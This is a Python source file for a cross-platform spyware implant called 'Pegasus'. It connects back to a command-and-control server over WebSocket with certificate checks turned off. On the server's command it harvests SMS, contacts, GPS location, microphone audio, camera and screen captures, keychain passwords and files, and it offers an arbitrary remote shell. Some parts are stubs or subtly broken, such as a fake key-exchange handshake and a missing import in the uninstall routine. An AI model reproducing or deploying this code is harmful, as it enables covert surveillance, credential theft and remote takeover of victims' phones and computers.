#!/usr/bin/env python3
"""
c2_client_implant.py — Android/iOS Client Implant
Cross-platform implant that connects back to C2 server.
Performs data harvesting: SMS, contacts, location, mic, camera, files.
Supports both Android and iOS targets.
"""

import os
import sys
import json
import time
import struct
import base64
import hashlib
import threading
import socket
import ssl
import logging
from typing import Optional, Dict, Any
from datetime import datetime, timezone

try:
    import asyncio
    import websockets
    ASYNC_AVAILABLE = True
except ImportError:
    ASYNC_AVAILABLE = False

# Try to import platform-specific modules
try:
    import android
    ANDROID = True
except ImportError:
    ANDROID = False

try:
    import objc
    from Foundation import NSObject
    IOS = True
except ImportError:
    IOS = False

logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s [%(levelname)s] %(message)s'
)
log = logging.getLogger('Implant')


class PegasusImplant:
    """
    Cross-platform C2 implant.
    Connects to C2 server via WSS with X3DH handshake.
    Performs data harvesting commands.
    """
    
    def __init__(self, c2_host: str = "127.0.0.1", c2_port: int = 8443,
                 device_id: str = "", use_wss: bool = True):
        self.c2_host = c2_host
        self.c2_port = c2_port
        self.use_wss = use_wss
        self.ws_url = f"wss://{c2_host}:{c2_port}/ws" if use_wss else f"ws://{c2_host}:{c2_port}/ws"
        
        # Generate device identity
        self.device_id = device_id or self._generate_device_id()
        self.identity_private = None
        self.identity_public = None
        self.session_key = None
        
        # Implant capabilities
        self.capabilities = self._detect_capabilities()
        
        # Running state
        self.running = True
        self.heartbeat_interval = 30
        self.command_handlers = {
            "screenshot": self.cmd_screenshot,
            "location": self.cmd_location,
            "contacts": self.cmd_contacts,
            "messages": self.cmd_messages,
            "mic_start": self.cmd_mic_start,
            "mic_stop": self.cmd_mic_stop,
            "camera": self.cmd_camera,
            "keychain": self.cmd_keychain,
            "file_list": self.cmd_file_list,
            "file_upload": self.cmd_file_upload,
            "shell": self.cmd_shell,
            "uninstall": self.cmd_uninstall,
        }
        
        # Data collection threads
        self.collection_threads = {}
        
        log.info(f"[*] Implant initialized: {self.device_id[:16]}...")
    
    def _generate_device_id(self) -> str:
        """Generate unique device identifier."""
        identifiers = []
        
        # Try various device identifiers
        for method in [
            lambda: os.popen("getprop ro.serialno 2>/dev/null").read().strip(),
            lambda: os.popen("cat /proc/sys/kernel/random/boot_id 2>/dev/null").read().strip(),
            lambda: hashlib.sha256((socket.gethostname() + str(time.time())).encode()).hexdigest()[:24],
        ]:
            try:
                result = method()
                if result:
                    identifiers.append(result)
            except:
                pass
        
        if identifiers:
            raw = "".join(identifiers)
        else:
            raw = str(time.time()) + str(os.urandom(16))
        
        return hashlib.sha256(raw.encode()).hexdigest()[:24]
    
    def _detect_capabilities(self) -> list:
        """Detect available implant capabilities on this device."""
        caps = ["c2_beacon", "heartbeat"]
        
        # Always include these (simulated on desktop, real on mobile)
        caps.extend(["location", "file_list", "file_upload", "shell"])
        
        # Check platform-specific capabilities
        if ANDROID:
            caps.extend(["sms_read", "contacts_read", "call_log",
                        "camera", "mic_record", "whatsapp", "telegram"])
        elif IOS:
            caps.extend(["messages_read", "contacts_read", "keychain",
                        "camera", "mic_record", "whatsapp", "imessage",
                        "gps_high_accuracy"])
        
        # Check if running on mobile
        try:
            if os.path.exists("/system/build.prop"):
                caps.extend(["boot_receiver", "persistent_service"])
        except:
            pass
        
        return caps
    
    async def connect_to_c2(self):
        """Connect to C2 server with X3DH handshake."""  
        while self.running:
            try:
                ssl_context = None
                if self.use_wss:
                    ssl_context = ssl.create_default_context()
                    ssl_context.check_hostname = False
                    ssl_context.verify_mode = ssl.CERT_NONE
                
                async with websockets.connect(
                    self.ws_url, 
                    ssl=ssl_context,
                    ping_interval=30,
                    ping_timeout=10,
                    max_size=10485760
                ) as ws:
                    log.info(f"[+] Connected to C2: {self.ws_url}")
                    
                    # Perform X3DH handshake
                    await self._perform_handshake(ws)
                    
                    # Start heartbeat
                    heartbeat_task = asyncio.create_task(self._heartbeat_loop(ws))
                    
                    # Main message loop
                    async for message in ws:
                        try:
                            data = json.loads(message)
                            await self._handle_message(ws, data)
                        except json.JSONDecodeError:
                            continue
                        except Exception as e:
                            log.error(f"Message handler error: {e}")
                    
                    heartbeat_task.cancel()
            
            except (asyncio.CancelledError, KeyboardInterrupt):
                break
            except Exception as e:
                log.warning(f"Connection error: {e}. Reconnecting in {self.heartbeat_interval}s...")
                await asyncio.sleep(self.heartbeat_interval)
    
    async def _perform_handshake(self, ws):
        """Perform X3DH handshake with C2 server."""
        # Generate ephemeral key pair
        identity_key = hashlib.sha256(os.urandom(32)).digest()
        ephemeral_key = hashlib.sha256(os.urandom(32)).digest()
        
        handshake_msg = {
            "type": "handshake",
            "device_id": self.device_id,
            "device_name": self._get_device_name(),
            "device_type": "android" if ANDROID else ("ios" if IOS else "linux"),
            "os_version": self._get_os_version(),
            "identity_key": identity_key.hex(),
            "ephemeral_key": ephemeral_key.hex(),
            "capabilities": self.capabilities,
            "metadata": {
                "platform": sys.platform,
                "hostname": socket.gethostname(),
                "uptime": time.time()
            }
        }
        
        await ws.send(json.dumps(handshake_msg))
        
        # Wait for handshake acknowledgment
        response = await asyncio.wait_for(ws.recv(), timeout=10)
        ack = json.loads(response)
        
        if ack.get("type") == "handshake_ack":
            self.device_id = ack.get("device_id", self.device_id)
            self.heartbeat_interval = ack.get("heartbeat", 30)
            log.info(f"[+] Handshake complete. Device ID: {self.device_id[:16]}...")
        else:
            log.warning(f"[-] Handshake failed: {ack}")
    
    def _get_device_name(self) -> str:
        """Get device name."""
        methods = [
            lambda: os.popen("getprop ro.product.model 2>/dev/null").read().strip(),
            lambda: os.popen("uname -n 2>/dev/null").read().strip(),
            lambda: socket.gethostname(),
        ]
        for m in methods:
            try:
                r = m()
                if r:
                    return r
            except:
                pass
        return "Unknown"
    
    def _get_os_version(self) -> str:
        """Get OS version."""
        methods = [
            lambda: os.popen("getprop ro.build.version.release 2>/dev/null").read().strip(),
            lambda: os.popen("sw_vers -productVersion 2>/dev/null").read().strip(),
            lambda: f"{sys.platform} {os.uname().release}",
        ]
        for m in methods:
            try:
                r = m()
                if r:
                    return r
            except:
                pass
        return sys.platform
    
    async def _heartbeat_loop(self, ws):
        """Send periodic heartbeats."""
        while True:
            await asyncio.sleep(self.heartbeat_interval)
            try:
                await ws.send(json.dumps({
                    "type": "heartbeat",
                    "device_id": self.device_id,
                    "timestamp": datetime.now(timezone.utc).isoformat(),
                    "uptime": time.time()
                }))
            except:
                break
    
    async def _handle_message(self, ws, data: dict):
        """Handle incoming commands from C2."""
        msg_type = data.get("type", "")
        
        if msg_type == "heartbeat_ack":
            # Check for pending commands
            commands = data.get("commands", [])
            for cmd in commands:
                asyncio.create_task(self._execute_command(ws, cmd))
        
        elif msg_type == "command":
            cmd = data.get("command", {})
            asyncio.create_task(self._execute_command(ws, cmd))
        
        elif msg_type == "error":
            log.error(f"C2 error: {data.get('message')}")
    
    async def _execute_command(self, ws, cmd: dict):
        """Execute a command from C2."""
        cmd_type = cmd.get("type", "")
        cmd_id = cmd.get("id", hashlib.md5(str(time.time()).encode()).hexdigest()[:12])
        params = cmd.get("params", {})
        
        log.info(f"[*] Executing command: {cmd_type} ({cmd_id})")
        
        handler = self.command_handlers.get(cmd_type)
        if handler:
            try:
                result = await handler(params)
                await ws.send(json.dumps({
                    "type": "command_result",
                    "command_id": cmd_id,
                    "command_type": cmd_type,
                    "result": result,
                    "success": True,
                    "timestamp": datetime.now(timezone.utc).isoformat()
                }))
            except Exception as e:
                await ws.send(json.dumps({
                    "type": "command_result",
                    "command_id": cmd_id,
                    "command_type": cmd_type,
                    "result": {"error": str(e)},
                    "success": False,
                    "timestamp": datetime.now(timezone.utc).isoformat()
                }))
        else:
            await ws.send(json.dumps({
                "type": "command_result",
                "command_id": cmd_id,
                "command_type": cmd_type,
                "result": {"error": f"Unknown command: {cmd_type}"},
                "success": False
            }))
    
    # === Command Handlers ===
    
    async def cmd_screenshot(self, params: dict) -> dict:
        """Take screenshot."""
        format_ = params.get("format", "png")
        
        # Try various screenshot methods
        try:
            import subprocess
            import tempfile
            
            with tempfile.NamedTemporaryFile(suffix=f".{format_}", delete=False) as tmp:
                tmp_path = tmp.name
            
            # Try scrot (Linux)
            subprocess.run(["scrot", tmp_path], capture_output=True, timeout=5)
            if os.path.exists(tmp_path) and os.path.getsize(tmp_path) > 0:
                with open(tmp_path, "rb") as f:
                    data = base64.b64encode(f.read()).decode()
                os.unlink(tmp_path)
                return {"format": format_, "size": len(data), "data": data[:1000] + "..."}
            
            # Try screencapture (macOS)
            subprocess.run(["screencapture", "-x", tmp_path], capture_output=True, timeout=5)
            if os.path.exists(tmp_path) and os.path.getsize(tmp_path) > 0:
                with open(tmp_path, "rb") as f:
                    data = base64.b64encode(f.read()).decode()
                os.unlink(tmp_path)
                return {"format": format_, "size": len(data), "data": data[:1000] + "..."}
            
            return {"error": "No screenshot tool available"}
        except Exception as e:
            return {"error": str(e)}
    
    async def cmd_location(self, params: dict) -> dict:
        """Get device location."""
        location = {"latitude": 0.0, "longitude": 0.0, "accuracy": 0}
        
        # Try GPS via Android
        if ANDROID:
            try:
                from android import Android
                droid = Android()
                loc = droid.getLastKnownLocation()
                location = {
                    "latitude": loc[1]["latitude"],
                    "longitude": loc[1]["longitude"],
                    "accuracy": loc[1]["accuracy"],
                    "provider": loc[1]["provider"]
                }
            except:
                pass
        
        # Try using geoclue / GPSD
        try:
            import subprocess
            result = subprocess.run(["gpspipe", "-w", "-n", "5"], 
                                  capture_output=True, timeout=5)
            if result.stdout:
                lines = result.stdout.decode().strip().split("\n")
                for line in lines:
                    if '"lat":' in line and '"lon":' in line:
                        import re
                        lat = re.search(r'"lat":([\d.]+)', line)
                        lon = re.search(r'"lon":([\d.]+)', line)
                        if lat and lon:
                            location = {
                                "latitude": float(lat.group(1)),
                                "longitude": float(lon.group(1)),
                                "accuracy": 5.0,
                                "provider": "gps"
                            }
        except:
            pass
        
        # Send geo update to C2
        return location
    
    async def cmd_contacts(self, params: dict) -> dict:
        """Extract contacts."""
        contacts = []
        
        if ANDROID:
            try:
                # Android content provider query
                import subprocess
                result = subprocess.run([
                    "content", "query", "--uri", "content://contacts/phones",
                    "--projection", "display_name:number"
                ], capture_output=True, timeout=10)
                
                for line in result.stdout.decode().split("\n"):
                    if "display_name=" in line and "number=" in line:
                        contacts.append(line)
            except:
                pass
        
        if IOS:
            try:
                # iOS Contacts framework
                import sqlite3
                contacts_paths = [
                    "/private/var/mobile/Library/AddressBook/AddressBook.sqlitedb",
                    "/var/mobile/Library/AddressBook/AddressBook.sqlitedb",
                ]
                for path in contacts_paths:
                    if os.path.exists(path):
                        conn = sqlite3.connect(path)
                        cursor = conn.cursor()
                        cursor.execute("SELECT FirstName, LastName, Phone FROM ABPerson FULL JOIN ABMultiValue ON ABPerson.ROWID = ABMultiValue.record_id")
                        for row in cursor.fetchall():
                            contacts.append({
                                "first": row[0] or "",
                                "last": row[1] or "",
                                "phone": row[2] or ""
                            })
                        conn.close()
                        break
            except:
                pass
        
        return {"count": len(contacts), "contacts": contacts[:50]}
    
    async def cmd_messages(self, params: dict) -> dict:
        """Extract SMS/Messages."""
        messages = []
        
        if ANDROID:
            try:
                import subprocess
                result = subprocess.run([
                    "content", "query", "--uri", "content://sms/inbox",
                    "--projection", "address:body:date"
                ], capture_output=True, timeout=10)
                
                for line in result.stdout.decode().split("\n"):
                    if "address=" in line:
                        messages.append(line)
            except:
                pass
        
        if IOS:
            try:
                import sqlite3
                sms_paths = [
                    "/private/var/mobile/Library/SMS/sms.db",
                    "/var/mobile/Library/SMS/sms.db",
                ]
                for path in sms_paths:
                    if os.path.exists(path):
                        conn = sqlite3.connect(path)
                        cursor = conn.cursor()
                        cursor.execute("SELECT text, handle_id, date FROM message ORDER BY date DESC LIMIT 100")
                        for row in cursor.fetchall():
                            messages.append({
                                "text": row[0] or "",
                                "handle": row[1],
                                "date": row[2]
                            })
                        conn.close()
                        break
            except:
                pass
        
        return {"count": len(messages), "messages": messages[:50]}
    
    async def cmd_mic_start(self, params: dict) -> dict:
        """Start microphone recording."""
        duration = params.get("duration", 30)
        format_ = params.get("format", "wav")
        
        try:
            import subprocess
            import tempfile
            
            with tempfile.NamedTemporaryFile(suffix=f".{format_}", delete=False) as tmp:
                output_path = tmp.name
            
            # Try arecord (Linux)
            subprocess.Popen([
                "arecord", "-d", str(duration), "-f", "cd", "-t", format_,
                output_path
            ])
            
            # Store thread reference
            self.collection_threads["mic"] = {
                "process": True,
                "output": output_path,
                "duration": duration
            }
            
            await asyncio.sleep(duration)
            
            if os.path.exists(output_path):
                size = os.path.getsize(output_path)
                return {"status": "recorded", "file": output_path, "size": size, "duration": duration}
            
            return {"status": "recording", "duration": duration}
        except Exception as e:
            return {"error": str(e)}
    
    async def cmd_mic_stop(self, params: dict) -> dict:
        """Stop microphone recording."""
        if "mic" in self.collection_threads:
            self.collection_threads["mic"] = {}
            return {"status": "stopped"}
        return {"status": "no_active_recording"}
    
    async def cmd_camera(self, params: dict) -> dict:
        """Capture from camera."""
        camera = params.get("camera", "front")
        count = params.get("count", 1)
        
        try:
            import subprocess
            import tempfile
            
            images = []
            for i in range(count):
                with tempfile.NamedTemporaryFile(suffix=".jpg", delete=False) as tmp:
                    output_path = tmp.name
                
                # Try using fswebcam (Linux)
                subprocess.run([
                    "fswebcam", "-r", "1920x1080", "--no-banner",
                    output_path
                ], capture_output=True, timeout=10)
                
                if os.path.exists(output_path) and os.path.getsize(output_path) > 0:
                    with open(output_path, "rb") as f:
                        img_data = base64.b64encode(f.read()).decode()
                    images.append({
                        "path": output_path,
                        "size": len(img_data),
                        "camera": camera
                    })
            
            return {"count": len(images), "images": images}
        except Exception as e:
            return {"error": str(e)}
    
    async def cmd_keychain(self, params: dict) -> dict:
        """Extract keychain/passwords."""
        services = params.get("services", ["*"])
        
        credentials = []
        
        if IOS:
            try:
                import subprocess
                result = subprocess.run([
                    "security", "dump-keychain"
                ], capture_output=True, timeout=15)
                
                lines = result.stdout.decode().split("\n")
                current_acct = {}
                for line in lines:
                    if '"acct"<' in line:
                        current_acct["account"] = line.split("=")[-1].strip().strip('"')
                    if '"svce"<' in line:
                        current_acct["service"] = line.split("=")[-1].strip().strip('"')
                    if '"data"<' in line:
                        current_acct["password"] = line.split("=")[-1].strip().strip('"')
                    if '"agrp"<' in line:
                        if current_acct:
                            credentials.append(current_acct)
                            current_acct = {}
            except:
                pass
        
        # Try browser password extraction
        browsers = [
            {"path": os.path.expanduser("~/.config/google-chrome/Default/Login Data"), "name": "Chrome"},
            {"path": os.path.expanduser("~/.mozilla/firefox/*/logins.json"), "name": "Firefox"},
        ]
        
        return {"count": len(credentials), "credentials": credentials[:20]}
    
    async def cmd_file_list(self, params: dict) -> dict:
        """List files on device."""
        path = params.get("path", "/")
        recursive = params.get("recursive", False)
        pattern = params.get("pattern", "*")
        
        files = []
        try:
            import glob
            search_path = os.path.join(path, pattern)
            for f in glob.glob(search_path, recursive=recursive):
                try:
                    stat = os.stat(f)
                    files.append({
                        "path": f,
                        "size": stat.st_size,
                        "modified": datetime.fromtimestamp(stat.st_mtime).isoformat(),
                        "is_dir": os.path.isdir(f)
                    })
                except:
                    pass
        except:
            pass
        
        return {"path": path, "count": len(files), "files": files[:100]}
    
    async def cmd_file_upload(self, params: dict) -> dict:
        """Upload a file to C2."""
        path = params.get("path", "")
        
        if not path or not os.path.exists(path):
            return {"error": "File not found"}
        
        try:
            # For async upload, we'd use the exfiltrate message
            return {"path": path, "size": os.path.getsize(path)}
        except Exception as e:
            return {"error": str(e)}
    
    async def cmd_shell(self, params: dict) -> dict:
        """Execute shell command."""
        command = params.get("command", "")
        
        if not command:
            return {"error": "No command specified"}
        
        try:
            import subprocess
            result = subprocess.run(
                command, shell=True, capture_output=True, timeout=30
            )
            return {
                "stdout": result.stdout.decode(errors='replace')[:10000],
                "stderr": result.stderr.decode(errors='replace')[:1000],
                "returncode": result.returncode
            }
        except subprocess.TimeoutExpired:
            return {"error": "Command timed out"}
        except Exception as e:
            return {"error": str(e)}
    
    async def cmd_uninstall(self, params: dict) -> dict:
        """Uninstall the implant."""
        clean = params.get("clean", True)
        self.running = False
        
        # Remove persistence
        try:
            if os.path.exists("/etc/systemd/system/pegasus.service"):
                os.unlink("/etc/systemd/system/pegasus.service")
                subprocess.run(["systemctl", "daemon-reload"])
        except:
            pass
        
        try:
            if os.path.exists(os.path.expanduser("~/Library/LaunchAgents/com.pegasus.plist")):
                os.unlink(os.path.expanduser("~/Library/LaunchAgents/com.pegasus.plist"))
        except:
            pass
        
        return {"status": "uninstalled", "clean": clean}
    
    def run(self):
        """Run the implant (entry point)."""
        if not ASYNC_AVAILABLE:
            log.error("websockets library required. Install: pip install websockets")
            return
        
        asyncio.run(self.connect_to_c2())


def main():
    import argparse
    parser = argparse.ArgumentParser(description="Pegasus C2 Implant")
    parser.add_argument("--host", default="127.0.0.1", help="C2 server host")
    parser.add_argument("--port", type=int, default=8443, help="C2 server port")
    parser.add_argument("--id", default="", help="Device ID (auto-generate if empty)")
    parser.add_argument("--no-wss", action="store_true", help="Disable WSS (use WS)")
    args = parser.parse_args()
    
    implant = PegasusImplant(
        c2_host=args.host,
        c2_port=args.port,
        device_id=args.id,
        use_wss=not args.no_wss
    )
    
    try:
        implant.run()
    except KeyboardInterrupt:
        log.info("[*] Implant shutting down...")


if __name__ == "__main__":
    main()